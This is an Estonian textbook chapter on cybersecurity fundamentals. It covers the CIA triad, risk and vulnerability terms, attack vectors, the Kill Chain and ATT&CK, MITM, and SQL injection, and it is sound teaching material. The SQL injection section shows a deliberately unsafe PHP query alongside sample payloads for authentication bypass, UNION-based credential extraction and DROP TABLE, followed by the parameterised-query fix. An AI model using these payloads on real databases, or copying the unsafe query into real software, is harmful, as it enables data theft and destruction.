[← 23. UUS: Windows, Linux ja macOS võrdluses](23-windows-linux-macos.md) · [Sisukord](../README.md) · [25. UUS: Krüptograafia ajalugu ja põhimõisted →](25-kruptograafia-ajalugu.md)

## 24. UUS: Küberturbe põhimõisted ja ründevektorid

Peatükid 24–31 moodustavad III osa **„Küberturbe alused“**. Peatükk 24 annab ühise mõistestiku: mida me kaitseme, kes ründab ja miks, kust ründaja sisse pääseb ning kuidas rünne samm-sammult kulgeb. Peatükid 25–30 käsitlevad krüptograafiat ja peatükk 31 õigus- ja juhtimisraamistikku. Ründeid ja kaitset käsitlevad praktilisemalt kaks lisamaterjali: [Peamised küberohud: teooria, ründevektorid ja praktika](https://github.com/valdonolvak/kyberturvalisus/blob/main/K%C3%BCberturbe_alused/Peamised%20k%C3%BCberohud%20teooria%2C%20r%C3%BCndevektorid%20ja%20praktika.md) ja [Küberhügieeni 12 põhimõtet](https://github.com/valdonolvak/kyberturvalisus/blob/main/K%C3%BCberh%C3%BCgieeni%2012%20p%C3%B5him%C3%B5tet%20%E2%80%93%20%C3%B5ppematerjal%20n%C3%A4idete%20ja%20anal%C3%BC%C3%BCsiga.md).

**Pärast peatüki läbimist õppija:**

- selgitab konfidentsiaalsuse, tervikluse ja käideldavuse tähendust ning toob iga kohta ründe ja kaitse näite;
- eristab mõisteid vara, oht, nõrkus, eksploit, risk ja meede ning hindab lihtsat riski;
- kirjeldab levinumaid ründevektoreid, nende tunnuseid ja kaitset;
- kirjeldab rünnet Cyber Kill Chaini etappide ja MITRE ATT&CK (*Adversarial Tactics, Techniques, and Common Knowledge*) taktikate abil;
- selgitab MITM-i (*Man-in-the-Middle*), SQL-süsti (SQL – *Structured Query Language*), XSS-i (*Cross-Site Scripting*) ja DDoS-i (*Distributed Denial of Service*) toimimist ning tõrjet.

### 24.1 Infoturve, küberturve ja ründajad

**Infoturve** kaitseb teavet igal kujul: paberil, peas ja arvutis. **Küberturve** on selle osa, mis tegeleb digitaalsete süsteemide ja võrkudega. Praktikas kasutatakse mõlemat sõna sageli sünonüümidena. Oluline on mõista, et küberturve ei ole ainult tehnika: sama tähtsad on inimesed (kas töötaja tunneb õngitsuskirja ära), protsessid (kas varukoopia taastamist on harjutatud) ja juhtimine (kas keegi vastutab).

Kaitse planeerimisel tuleb teada, kes võiks rünnata ja miks. Eri ründajatel on erinevad eesmärgid, oskused ja vastupidavus.

| Ründaja tüüp | Eesmärk | Tüüpiline tegevus | Näide |
| --- | --- | --- | --- |
| Kurjategijad, lunavararühmad | raha | lunavara, andmete väljapressimine, pangakontode tühjendamine | lunavara krüpteerib haigla failid ja nõuab lunaraha |
| Riiklikud ründajad (APT – *Advanced Persistent Threat*) | luure, sabotaaž, mõjutamine | pikaajaline varjatud kohalolek, tarneahela ründed | ründaja varastab ministeeriumi e-kirju kuude kaupa |
| Häktivistid | poliitiline sõnum | DDoS, veebilehtede rikkumine, lekked | 2007. aastal halvati DDoS-rünnakutega Eesti riigi- ja pangaveebid |
| Siseoht | kättemaks, raha või tahtmatu viga | andmete kaasavõtmine, valesti saadetud e-kiri | lahkuv töötaja kopeerib kliendiandmebaasi |
| Oportunistlikud ründajad | lõbu, kuulsus, väike tulu | valmis tööriistad, kogu interneti skaneerimine | avatud RDP-port (RDP – *Remote Desktop Protocol*) leitakse tunni jooksul ja seda hakatakse parooliga proovima |

**Oluline järeldus:** enamik organisatsioone ei ole sihtmärk mitte sellepärast, et keegi neid valis, vaid sellepärast, et automaatne skanner leidis nõrkuse. Seepärast on põhiline küberhügieen (paikamine, MFA – *Multi-Factor Authentication*, varukoopiad) kõige suurema mõjuga meede ka väikeses organisatsioonis.

### 24.2 Turvaomadused: CIA kolmik

![CIA kolmik ja risk · oht, nõrkus, vara](../pildid/24-a.png)

Joonis: infoturbe kolm põhiomadust (CIA – *Confidentiality, Integrity, Availability*) ja riski tekkimine. Iga rünne kahjustab vähemalt ühte omadust. Risk tekib alles siis, kui oht leiab nõrkuse, mille kaudu vara kahjustada.

> 🖱️ **Proovi ise:** [klassifitseeri rünne CIA järgi](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#cia). Loe olukord ja vali, milline omadus sai pihta.

#### Konfidentsiaalsus (confidentiality)

Teavet näevad ainult need, kellel on selleks õigus. Konfidentsiaalsus on rikutud, kui õpilane näeb teiste õpilaste hindeid, kui lekib kliendiandmebaas või kui keegi kuulab krüpteerimata WiFi-võrgus paroole pealt.

Kaitsemeetmed: **juurdepääsuõigused** (vähimate õiguste põhimõte, ptk 18), **autentimine ja MFA**, **krüpteerimine** kettal (BitLocker) ja võrgus (TLS – *Transport Layer Security*), andmete **klassifitseerimine** (avalik, asutusesisene, piiratud) ning ekraani lukustamine.

#### Terviklus (integrity)

Teave on õige ja täielik ning seda ei ole muudetud ilma loata. Terviklus on rikutud, kui ründaja muudab arve pangakontot, kui pahavara asendab süsteemifaili või kui keegi kustutab logist oma jäljed. Terviklus hõlmab ka seda, et muudatus on jälgitav: kes, millal ja mida muutis.

Kaitsemeetmed: **räsid ja kontrollsummad** (ptk 27), **digiallkirjad** (ptk 29), **versioonihaldus** ja muutmisõiguste piiramine, **auditlogid**, mida haldur ise kustutada ei saa.

#### Käideldavus (availability)

Teave ja teenused on kasutatavad siis, kui neid vaja on. Käideldavus on rikutud DDoS-rünnaku, lunavara, riistvararikke, voolukatkestuse ja ka halva seadistuse korral (nt täis saanud ketas).

Kaitsemeetmed: **varukoopiad** ja harjutatud taastamine, **reservsüsteemid** (RAID – *Redundant Array of Independent Disks*, klaster, teine andmekeskus), **DDoS-kaitse**, **toimepidevuse plaan**, kettaruumi ja koormuse **jälgimine**.

#### Omaduste vastuolud ja lisaomadused

Omadused võivad omavahel vastuolus olla. Väga range konfidentsiaalsus (iga faili jaoks eraldi kinnitus) vähendab käideldavust. Väga hea käideldavus (andmed kümnes kohas) suurendab lekkeriski. Turvaarhitekti töö on leida tasakaal, mis sobib konkreetse vara väärtusega.

Lisaks kolmikule räägitakse sageli ka järgmistest omadustest:

- **autentsus** – andmed või sõnum pärinevad tõesti sellelt, kes väidab end olevat saatja;
- **mittesalgamine** (non-repudiation) – allkirjastaja ei saa hiljem eitada, et ta allkirjastas (ptk 29);
- **vastutus ja jälgitavus** (accountability) – iga tegevuse saab siduda konkreetse isikuga.

### 24.3 Vara, oht, nõrkus, ekspluit ja risk

Neid mõisteid aetakse sageli segi. Vaatame neid ühe näite abil: **kooli õppeinfosüsteem, mis on avatud internetti**.

| Mõiste | Tähendus | Näide õppeinfosüsteemi kohta |
| --- | --- | --- |
| Vara (asset) | miski, millel on organisatsioonile väärtus | õppijate hinded ja isikuandmed, süsteemi kättesaadavus |
| Oht (threat) | võimalik kahjulik sündmus või selle põhjustaja | lunavararühm, hindeid muuta sooviv õpilane |
| Nõrkus (vulnerability) | viga või puudus, mida saab ära kasutada | veebirakenduse vana versioon, õpetaja nõrk parool, MFA puudumine |
| Ekspluit (exploit) | kood või võte, mis nõrkust kasutab | avalik skript, mis kasutab vana versiooni viga |
| Mõju (impact) | kahju, kui oht realiseerub | hinded lekivad või neid muudetakse, kool peab teavitama Andmekaitse Inspektsiooni |
| Tõenäosus (likelihood) | kui tõenäoline on, et see juhtub | kõrge, kui ekspluit on avalik ja süsteem internetis |
| Risk | tõenäosus × mõju | „kõrge risk: avalik ekspluit ja tundlikud andmed“ |
| Meede (control) | tegevus, mis vähendab tõenäosust või mõju | paikamine, MFA, varukoopia, ligipääs ainult VPN-i (*Virtual Private Network*) kaudu |

**Riski lihtne hindamine.** Hinda tõenäosust ja mõju skaalal 1–3 (madal, keskmine, kõrge) ja korruta. Tulemus 1–2 on madal risk, 3–4 keskmine ja 6–9 kõrge. Õppeinfosüsteemi näites: tõenäosus 3 (avalik ekspluit) × mõju 3 (isikuandmed) = 9, ehk kõrge risk. Kui süsteem paigatakse ja sinna pääseb ainult MFA-ga, langeb tõenäosus 1-ni ja risk on 3 – keskmine. Mõju ei muutunud, sest andmed on endiselt samad. Mõju vähendaksid näiteks andmete minimeerimine ja krüpteerimine. Riskihaldusest räägib täpsemalt peatükk 31.

> 🖱️ **Proovi ise:** [riskikalkulaator](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#risk). Keera tõenäosust ja mõju ning vaata, kuidas meede riski liigutab.

#### Nõrkuse elukaar, CVE ja CVSS

![nõrkuse elukaar · nullpäev ja paikamata aken](../pildid/24-b.png)

Joonis: nõrkuse elukaar. **Nullpäevane nõrkus** (zero-day) on nõrkus, mida ründaja kasutab enne, kui tootja on sellest teada saanud või paiga välja andnud. Palju sagedamini kasutavad ründajad aga aega, mis jääb paiga ilmumise ja selle paigaldamise vahele.

- **CVE** (*Common Vulnerabilities and Exposures*) on avalikult teada nõrkuse unikaalne tunnus, nt `CVE-2024-3400`. Sellega saavad tootja, administraator ja turvatarkvara rääkida samast veast.
- **CVSS** (*Common Vulnerability Scoring System*) hindab nõrkuse tehnilist raskust skaalal 0–10: 0,1–3,9 madal, 4,0–6,9 keskmine, 7,0–8,9 kõrge ja 9,0–10 kriitiline. Hinne arvestab näiteks seda, kas rünne käib üle võrgu, kas on vaja sisse logida ja kas on vaja kasutaja tegevust. Kehtiv versioon on CVSS 4.0 ([FIRST](https://www.first.org/cvss/)).
- CVSS **ei ole sinu risk**. Sama 9,8-punktiline nõrkus on internetis avatud VPN-seadmes kriitiline, kuid isoleeritud laborivõrgus väike. Seetõttu vaatavad administraatorid ka seda, kas nõrkust kasutatakse päriselt. USA küberagentuur CISA (*Cybersecurity and Infrastructure Security Agency*) peab avalikku **KEV-loetelu** (*Known Exploited Vulnerabilities*) nõrkustest, mida on rünnetes kasutatud ([CISA KEV](https://www.cisa.gov/known-exploited-vulnerabilities-catalog)). Selles loetelus olevad nõrkused tuleb paigata esimesena.
- Microsoft avaldab turvaparandused tavaliselt iga kuu teisel teisipäeval (**Patch Tuesday**).

### 24.4 Ründepind

**Ründepind** (attack surface) on kõigi nende kohtade summa, kust ründaja saab süsteemiga suhelda või sinna sisse pääseda. Mida suurem on ründepind, seda rohkem on kohti, kus võib olla nõrkus.

| Ründepinna osa | Näited | Kuidas vähendada |
| --- | --- | --- |
| Võrk | avatud pordid, internetis nähtav RDP, SMB (*Server Message Block*), haldusliides | sulge mittevajalikud pordid, haldus ainult VPN-i või haldusvõrgu kaudu |
| Tarkvara | iga paigaldatud programm, brauseri laiendus, vana PHP-versioon (PHP – *PHP: Hypertext Preprocessor*) | eemalda kasutamata tarkvara, uuenda, kasuta rakenduste lubamisloendit |
| Identiteedid | kasutajakontod, teenusekontod, vanad kontod, ühised paroolid | sulge lahkunute kontod, kasuta MFA-d, vaata õigused üle |
| Inimesed | e-post, telefon, sotsiaalmeedia | teadlikkuskoolitus, teatamise lihtne kanal |
| Füüsiline | lukustamata serveriruum, USB-pordid (USB – *Universal Serial Bus*), kaotatud sülearvuti | lukud, BitLocker, USB-seadmete kontroll |
| Tarneahel | IT-partneri (IT – *Information Technology*) kaugligipääs, tarkvara uuendused, pilveteenused | lepingud, tarnija ligipääsu piiramine ja logimine |

Ründepinda tuleb vaadata ka väljastpoolt. Teenused nagu Shodan ja Censys skaneerivad pidevalt kogu internetti ja näitavad, millised seadmed ja versioonid on nähtavad. Sama infot kasutavad ründajad. Iga suletud port, eemaldatud teenus ja kustutatud vana konto on üks võimalus vähem.

> 🖱️ **Proovi ise:** [vähenda ründepinda](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#rundepind). Lülita välja mittevajalik ja vaata, kuidas ründepind kahaneb.

### 24.5 Ründevektorid

**Ründevektor** on tee, mida mööda ründaja esimest korda süsteemi jõuab. Järgnevalt on kirjeldatud levinumad vektorid: kuidas need toimivad, kuidas neid ära tunda ja kuidas kaitsta.

> 🖱️ **Proovi ise:** [tunne ründevektor ära](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#vektorid). Loe vihje ja vali õige vektor.

#### Õngitsus ja sotsiaalne manipuleerimine

**Õngitsus** (phishing) kasutab ära inimese usaldust, kiirustamist või hirmu. Ründaja saadab e-kirja, mis näib tulevat pangalt, tarnijalt, juhilt või IT-osakonnalt, ja palub avada manuse, klõpsata lingil või sisestada parooli.

| Liik | Kirjeldus |
| --- | --- |
| Massõngitsus | sama kiri tuhandetele, nt „teie pakk ootab, makske tollimaks“ |
| Sihitud õngitsus (spear phishing) | kiri ühele inimesele, kasutades tema nime, ametit ja kolleegide nimesid |
| Ärikirja kompromiteerimine (BEC – *Business Email Compromise*) | ründaja esineb juhi või tarnijana ja palub teha makse uuele kontole |
| Vishing ja smishing | sama telefonikõne või SMS-i (*Short Message Service*) teel, nt „pangast helistatakse, kinnitage Smart-ID“ |
| QR-õngitsus (QR – *Quick Response*; quishing) | link peidetakse QR-koodi, mida e-posti filter ei loe |

**Õngitsuse tunnused:** kiirustamine („konto suletakse 2 tunni pärast“), ebatavaline palve (uus pangakonto, kinkekaardid), saatja aadress, mis erineb vähe õigest (`rnicrosoft.com`), link, mis viib teisele domeenile, ootamatu manus (`.zip`, `.html`, `.iso`, makrodega dokument) ning palve hoida asja saladuses.

**Kaitse:** teadlikkuskoolitus ja õngitsuse harjutused, lihtne viis kahtlasest kirjast teatada, e-posti filter, domeeni kaitse SPF-, DKIM- ja DMARC-kirjetega (SPF – *Sender Policy Framework*; DKIM – *DomainKeys Identified Mail*; DMARC – *Domain-based Message Authentication, Reporting and Conformance*; takistab sinu domeeni nimel võltskirjade saatmist), **õngitsuskindel MFA** (FIDO2-võti (FIDO – *Fast Identity Online*), pääsuvõti) ning reegel, et makse- ja kontoandmete muudatus kinnitatakse alati teise kanali kaudu (helistades teadaolevale numbrile).

#### Paroolirünnakud

- **Toore jõu rünne** (brute force) – ühe konto peal proovitakse palju paroole. Kaitse: kontolukustus, aeglustamine.
- **Paroolipihustamine** (password spraying) – paljudel kontodel proovitakse üht levinud parooli (nt `Talv2026!`). Kontolukustus ei aita, sest iga kontoga tehakse vaid üks katse.
- **Volituste täitmine** (credential stuffing) – teiste teenuste lekkest pärit e-posti ja parooli paare proovitakse sinu teenuses, sest inimesed kasutavad paroole korduvalt.
- **MFA väsitamine** (MFA fatigue) – ründaja teab parooli ja saadab kasutajale kümneid MFA-kinnituse palveid, kuni kasutaja tüdineb ja vajutab „Kinnita“.

**Kaitse:** pikad unikaalsed paroolid ja paroolihaldur, lekkinud paroolide keelamine, MFA koos numbri sobitamisega (number matching), õngitsuskindel MFA administraatoritele ning ebaõnnestunud sisselogimiste jälgimine.

#### Paikamata teenused

Ründajad otsivad automaatselt internetis nähtavaid seadmeid, mille tarkvaras on teadaolev nõrkus. Eriti ohustatud on **võrgu servas asuvad seadmed**: VPN-lüüsid, tulemüürid, e-posti- ja failiedastusserverid. Nendel puudub sageli EDR (*Endpoint Detection and Response*), need on alati internetis ja nende kaudu pääseb otse sisevõrku. Paljud suured intsidendid on alanud just VPN-seadme või tulemüüri nõrkusest.

**Kaitse:** varade nimekiri (sa ei saa paigata seda, millest sa ei tea), kriitiliste ja KEV-loetelus olevate nõrkuste paikamine päevade jooksul, tootja turvateadete jälgimine, haldusliidese peitmine internetist ning servaseadmete logide saatmine keskse jälgimise süsteemi.

#### Vale seadistus

Sageli ei ole vaja ühtegi tarkvaraviga: piisab vaikeparoolist, avalikuks jäetud pilvekaustast, internetti avatud andmebaasist ilma paroolita või RDP-st, mis on otse internetis. Vale seadistus tekib kiirustamisest („teen hiljem korda“), dokumenteerimata muudatustest ja testkeskkondadest, mis jäävad unustatuna tööle.

**Kaitse:** turvaline algseadistus (Microsoft Security Baselines, CIS Benchmarks), muudatuste haldus, regulaarne konfiguratsiooni kontroll ja välisskaneerimine.

#### Pahavara

**Pahavara** (malware) on üldnimetus pahatahtlikule tarkvarale.

| Liik | Mida teeb |
| --- | --- |
| Viirus | lisab end teistesse failidesse ja levib koos nendega |
| Uss (worm) | levib võrgus ise, ilma kasutaja tegevuseta (nt WannaCry 2017) |
| Troojalane | näib kasuliku programmina, kuid avab ründajale ukse |
| Lunavara (ransomware) | krüpteerib failid ja nõuab lunaraha; tänapäeval varastab enne ka andmed |
| Infovaras (infostealer) | varastab brauserisse salvestatud paroolid, küpsised ja seansid |
| Nuhkvara (spyware) | jälgib kasutajat |
| Botivõrgu klient | teeb arvutist osa botnetist, mida kasutatakse DDoS-iks ja rämpspostiks |
| Juurkomplekt (rootkit) | peidab end operatsioonisüsteemi sügavusse (ptk 18) |

Pahavara jõuab arvutisse e-kirja manuse, võltsitud allalaadimise, nakatunud USB-pulga või paikamata teenuse kaudu. **Kaitse:** EDR (nt Microsoft Defender for Endpoint), rakenduste lubamisloend (Smart App Control, App Control for Business), makrode blokeerimine internetist tulnud dokumentides, kasutaja töötamine ilma administraatoriõigusteta.

#### Tarneahela rünne

Ründaja ei ründa sihtmärki otse, vaid tema tarnijat: tarkvaratootjat, IT-teenuse pakkujat või avatud lähtekoodiga teeki. Tuntud näited: **SolarWinds** (2020) – ründajad lisasid tagaukse Orion-tarkvara uuendusse, mille paigaldasid tuhanded organisatsioonid; **XZ Utils** (2024) – ründaja töötas kaks aastat usaldusväärse kaasautorina, et lisada Linuxi pakkimisteeki tagauks, mille avastas juhuslikult Microsofti insener Andres Freund.

**Kaitse:** tarnijate turvanõuded lepingus, tarnijate kaugligipääsu piiramine ja logimine, allkirjastatud tarkvara, tarkvara koostisosade nimekiri (SBOM – *Software Bill of Materials*) ja kõrvalekallete jälgimine.

#### Siseoht

Siseoht võib olla **tahtlik** (rahulolematu töötaja) või **tahtmatu** (töötaja saadab tabeli valele adressaadile, jätab sülearvuti autosse). Tahtmatud vead on palju sagedasemad. **Kaitse:** vähimad õigused, lahkuja kontode kohene sulgemine, tundlike andmete liikumise jälgimine (DLP – *Data Loss Prevention*), logid ning kultuur, kus vigadest julgetakse rääkida.

#### Tehisintellekti väärkasutus

Tehisintellekt teeb vanad võtted tõhusamaks: õngitsuskirjad on veatus keeles ja isikupärastatud, häält saab kloonida mõne sekundi salvestuse põhjal ja võltsvideokõne näib usutav. 2024. aastal kandis Arupi Hongkongi kontori töötaja üle umbes 25 miljonit dollarit pärast videokõnet, kus kõik teised osalejad olid süvavõltsingud. AI-agentide (AI – *Artificial Intelligence*) endi vastu kasutatakse viipesüsti (ptk 21). **Kaitse:** maksete ja õiguste muudatuste kinnitamine teise kanali kaudu, kokkulepitud kontrollsõnad, teadlikkus.

### 24.6 Ründe käik: Cyber Kill Chain ja MITRE ATT&CK

Sihitud rünne ei ole üks hetk, vaid protsess, mis võib kesta päevi või kuid. Kui me teame ründe etappe, saame igas etapis küsida: kuidas me seda märkaksime ja kuidas selle katkestaksime?

![Cyber Kill Chain · seitse etappi ja kaitse igas etapis](../pildid/24-c.png)

Joonis: Lockheed Martini **Cyber Kill Chain** jagab sihitud ründe seitsmeks etapiks ([Lockheed Martin](https://www.lockheedmartin.com/en-us/capabilities/cyber/cyber-kill-chain.html)). Ründaja peab läbima kõik etapid, kaitsjale piisab ühe katkestamisest. Mida varem rünne katkeb, seda vähem kahju see teeb.

| Etapp | Mida ründaja teeb | Näide | Kaitse ja tuvastamine |
| --- | --- | --- | --- |
| 1. Luure (reconnaissance) | kogub infot sihtmärgi kohta | otsib LinkedInist raamatupidajate nimed, Shodanist VPN-seadme versiooni | vähem avalikku tehnilist infot, oma ründepinna kontroll |
| 2. Relvastamine (weaponization) | valmistab ette ründevahendi | makroga Wordi-fail või võltssisselogimisleht | ohuteave, tootja turvateated |
| 3. Kohaletoimetamine (delivery) | toimetab ründevahendi sihtmärgini | õngitsuskiri, nakatunud USB, ekspluit üle võrgu | e-posti filter, teadlikkus, tulemüür |
| 4. Ärakasutamine (exploitation) | kasutab nõrkust või inimese tegevust | kasutaja lubab makrod, VPN-seadme viga | paikamine, makrode blokeerimine, MFA |
| 5. Paigaldamine (installation) | jätab endale püsiva ligipääsu | tagauks, ajastatud ülesanne, uus kasutaja | EDR, rakenduste lubamisloend, kasutaja ilma admini-õigusteta |
| 6. Juhtimiskanal (command and control, C2) | loob ühenduse oma serveriga | HTTPS-ühendus (HTTPS – *Hypertext Transfer Protocol Secure*) tundmatule domeenile iga 5 minuti tagant | väljuva liikluse kontroll, DNS-filter (DNS – *Domain Name System*), anomaaliate tuvastus |
| 7. Tegevus eesmärgi nimel (actions on objectives) | teeb seda, milleks tuli | andmete väljavedu, lunavara käivitamine | segmentimine, DLP, varukoopiad, intsidendile reageerimine |

> 🖱️ **Proovi ise:** [pane Kill Chaini etapid järjekorda](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-pohimoisted.html#killchain). Klõpsa etappidel õiges järjekorras ja vaata õngitsus-lunavara näidet.

Kill Chaini kriitika on, et see on loodud välise ründaja ja pahavara mudeliks. Siseohtu ja pilvekontode ülevõtmist (kus pahavara polegi) kirjeldab see halvasti. Seetõttu kasutatakse tänapäeval sageli detailsemat mudelit.

**MITRE ATT&CK** on avalik ja pidevalt täienev kataloog sellest, mida ründajad päriselt teevad ([MITRE ATT&CK](https://attack.mitre.org/)). Kataloog koosneb:

- **taktikatest** – ründaja eesmärk antud hetkel (miks), nt *Initial Access* (esmane sissepääs);
- **tehnikatest** – kuidas eesmärk saavutatakse, igaühel oma tunnus, nt **T1566** *Phishing*, **T1078** *Valid Accounts* (kehtivad kontod), **T1486** *Data Encrypted for Impact* (lunavara);
- **rühmitustest ja tarkvarast** – milliseid tehnikaid konkreetsed ründerühmad kasutavad.

| Taktika | Ründaja eesmärk |
| --- | --- |
| Reconnaissance, Resource Development | info kogumine ja ründe taristu ettevalmistamine |
| Initial Access | esmane sissepääs (õngitsus, avalik teenus, kehtiv konto) |
| Execution | oma koodi käivitamine (PowerShell, makro) |
| Persistence | püsimine ka pärast taaskäivitamist |
| Privilege Escalation | kõrgemate õiguste saamine |
| Defense Evasion | kaitse vältimine (EDR-i väljalülitamine, logide kustutamine) |
| Credential Access | paroolide ja räside varastamine |
| Discovery | võrgu ja kontode uurimine |
| Lateral Movement | liikumine teistesse masinatesse |
| Collection, Command and Control | andmete kogumine ja kaugjuhtimine |
| Exfiltration | andmete väljavedu |
| Impact | kahju tekitamine (krüpteerimine, kustutamine, teenuse halvamine) |

Kaitsja kasutab ATT&CK-i kolmel viisil: **intsidendi kirjeldamiseks** ühises keeles, **tuvastusreeglite kirjutamiseks** ("kas me märkaksime T1003 ehk paroolide väljavõtmist mälust?") ja **lünkade leidmiseks** (millise taktika vastu meil tuvastus puudub).

### Näide: õngitsuskirjast lunavarani

![õngitsuskirjast lunavarani · kuus sammu](../pildid/24-d.png)

Joonis: tavaline lunavararünne organisatsiooni vastu. Iga sammu all on meede, mis selle sammu katkestaks.

Selline rünne võib päriselt kulgeda näiteks nii:

- **Esmaspäev 9:12.** Raamatupidaja saab kirja "Arve nr 4471 – maksetähtaeg täna". Link viib võltsitud Microsoft 365 sisselogimislehele. Ta sisestab parooli ja SMS-koodi. Ründaja kasutab mõlemat kohe (ATT&CK: T1566, T1078).
- **Esmaspäev 9:40.** Ründaja logib sisse ja loob postkastis reegli, mis peidab pangast tulevad kirjad (T1114 *Email Collection*, kaitsest kõrvalehiilimine).
- **Teisipäev – neljapäev.** Ründaja logib VPN-i kaudu sisevõrku, uurib võrku (Discovery), leiab vanast serverist administraatori parooli skriptifailist ja liigub RDP kaudu teistesse masinatesse (Lateral Movement).
- **Reede.** Ründaja kopeerib 40 GB dokumente pilvesalvestusse (Exfiltration) ja kustutab võrgus olevad varukoopiad.
- **Laupäev 2:00.** Kõik serverid krüpteeritakse korraga ja ekraanile ilmub lunarahanõue. Ründaja ähvardab lisaks andmed avaldada (topeltväljapressimine).

Vaata rünnet kaitsja pilguga:

- **esmaspäeva samm** katkeb, kui MFA on õngitsuskindel (FIDO2-turvavõti või pääsuvõti), sest võltslehele sisestatud kood ei aita ründajat;
- **postkastireegel** oleks märgatav, kui uute edasisuunamis- ja peitmisreeglite kohta tuleb hoiatus;
- **liikumine võrgus** aeglustub, kui tööjaamad ei saa üksteisega RDP või SMB kaudu suhelda ja administraatori paroole ei hoita failides;
- **40 GB väljavedu** reede õhtul peaks väljuva liikluse jälgimisel silma hakkama;
- **lunaraha** ei pea maksma, kui võrgust eraldatud varukoopia on olemas ja selle taastamist on harjutatud. Andmete väljaveo vastu varukoopia ei aita, seetõttu on vaja ka logimist ja väljuva liikluse kontrolli.

### 24.7 Võrgu- ja rakenduseründed

#### Vahendajarünne (MITM)

**Vahendajarünne** (*man-in-the-middle*, MITM) tähendab, et ründaja paigutab end kahe osapoole vahele. Mõlemad arvavad, et suhtlevad otse, kuid kogu liiklus käib läbi ründaja, kes saab seda lugeda ja muuta.

Kuidas ründaja vahele saab:

- **võlts-WiFi tugijaam** (evil twin) – kohvikus on avatud võrk "Kohvik\_WiFi" ja ründaja loob sama nimega tugevama signaaliga võrgu;
- **ARP-võltsimine** (ARP – *Address Resolution Protocol*) – kohtvõrgus teatab ründaja, et tema MAC-aadress (MAC – *Media Access Control*) kuulub vaikelüüsile, ja kogu liiklus läheb tema kaudu (vt ARP-i ptk 11);
- **DNS-i võltsimine** – ohver saab domeeninimele vale IP-aadressi (IP – *Internet Protocol*) ja jõuab ründaja serverisse;
- **võlts-DHCP-server** – jagab ründaja aadressi vaikelüüsi või DNS-serverina.

![vahendajarünne (MITM) · ilma krüpteerimiseta ja TLS-iga](../pildid/24-e.png)

Joonis: krüpteerimata ühenduses näeb ja muudab ründaja kõike. TLS-iga näeb ta ainult krüpteeritud baite. Kui ta esitab võltssertifikaadi, katkestab brauser ühenduse. TLS-i ja sertifikaate käsitleb peatükk 29.

**Kaitse:** krüpteerimine otsast otsani (HTTPS, TLS, VPN avalikus võrgus), **HSTS** (*HTTP Strict Transport Security*), mis keelab brauseril kasutada sama saidi puhul krüpteerimata HTTP-d (*Hypertext Transfer Protocol*), sertifikaadihoiatuste mitte eiramine ning võrguseadmetes DHCP (*Dynamic Host Configuration Protocol*) Snooping ja Dynamic ARP Inspection, mis blokeerivad võlts-DHCP- ja ARP-vastused.

#### SQL-süst

**SQL-süst** (SQL injection) tekib siis, kui programm kleebib kasutaja sisendi andmebaasipäringu teksti sisse. Andmebaas ei tea, milline osa tekstist on programmeerija kirjutatud käsk ja milline kasutaja sisend, seega võib sisend muutuda käsu osaks.

![SQL-süst · kleebitud ja parameetriga päring](../pildid/24-f.png)

Joonis: sisend `' OR '1'='1` muudab tingimuse alati tõeseks ja päring tagastab kõik kasutajad.

> 🖱️ **Proovi ise:** [interaktiivne näide](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-sql-syst-ja-xss.html#sqli). Kirjuta sisend ja vaata, milline osa sellest muutub käsuks.
>
> 🎬 **Vaata animatsiooni:** [rünne samm-sammult](https://valdonolvak.github.io/Operatsioonis-steemi-ja-k-berturbe-alused/interaktiivne/24-animatsioon.html#sql). Jälgi, kuidas sisend liigub brauserist serverisse ja andmebaasi, mida tagastatakse ja mis jääb serveri logisse.

Vaatame samm-sammult. Programm koostab päringu nii:

```php
// OHTLIK: sisend kleebitakse päringusse
$sql = "SELECT * FROM users WHERE name = '" . $_GET['nimi'] . "'";
```

Punkt (`.`) liidab PHP-s stringid kokku. Päring tekib kolmest tükist:

| Tükk | Kes kirjutas | Sisu |
| --- | --- | --- |
| 1 | programmeerija | `SELECT * FROM users WHERE name = '` (lõpeb avava ülakomaga) |
| 2 | kasutaja | `$_GET['nimi']` ehk URL-ist (*Uniform Resource Locator*) tulnud tekst, nt `?nimi=mari` |
| 3 | programmeerija | `'` (sulgev ülakoma) |

PHP ei tunne SQL-i. Ta liidab tekstid kokku ja saadab andmebaasile ühe stringi, milles ei ole enam näha, kus üks tükk lõppes ja teine algas. SQL-is tähistab ülakoma stringi algust ja lõppu. Kui kasutaja sisendis on ülakoma, sulgeb see programmeerija avatud stringi ja kõik järgnev loetakse käsuna.

| Sisend | Andmebaas saab | Mis juhtub |
| --- | --- | --- |
| `mari` | `WHERE name = 'mari'` | sisend jääb stringi sisse, leitakse Mari |
| `' OR '1'='1` | `WHERE name = '' OR '1'='1'` | tingimus on alati tõene ja päring tagastab kõik kasutajad; viimase ülakoma lisas programm ise |
| `' UNION SELECT kasutaja, parool FROM admins -- ` | `WHERE name = '' UNION SELECT kasutaja, parool FROM admins -- '` | tulemusele liidetakse teise tabeli andmed; `--` muudab rea lõpu kommentaariks |
| `'; DROP TABLE users; -- ` | `WHERE name = ''; DROP TABLE users; -- '` | kui ühendus lubab mitut käsku korraga, kustutatakse tabel |
| `O'Brien` | `WHERE name = 'O'Brien'` | rünnet pole, kuid päring katkeb süntaksiveaga – aus nimi lõhub päringu sama vea tõttu |

Sisselogimisvormis tähendab teine rida sageli sisselogimist ilma paroolita.

Lahendus on **parameetritega päring** (prepared statement):

```php
// TURVALINE: päring ja sisend saadetakse eraldi
$stmt = $pdo->prepare("SELECT * FROM users WHERE name = ?");
$stmt->execute([$_GET['nimi']]);
```

Päring jõuab andmebaasi kahes osas:

1. `prepare()` saadab päringu **struktuuri** koos kohahoidjaga `?`. Andmebaas parsib selle ja käsu kuju on edaspidi lukus.
2. `execute()` saadab **väärtuse** eraldi. Andmebaas paneb selle `?` kohale andmena ega parsi seda SQL-ina.

Väärtust ei tõlgendata kunagi käsuna, olgu selles mis tahes märgid. Sisendi `' OR '1'='1` korral otsib andmebaas kasutajat, kelle nimi on täpselt `' OR '1'='1`, ega leia teda. `O'Brien` leitakse aga õigesti.

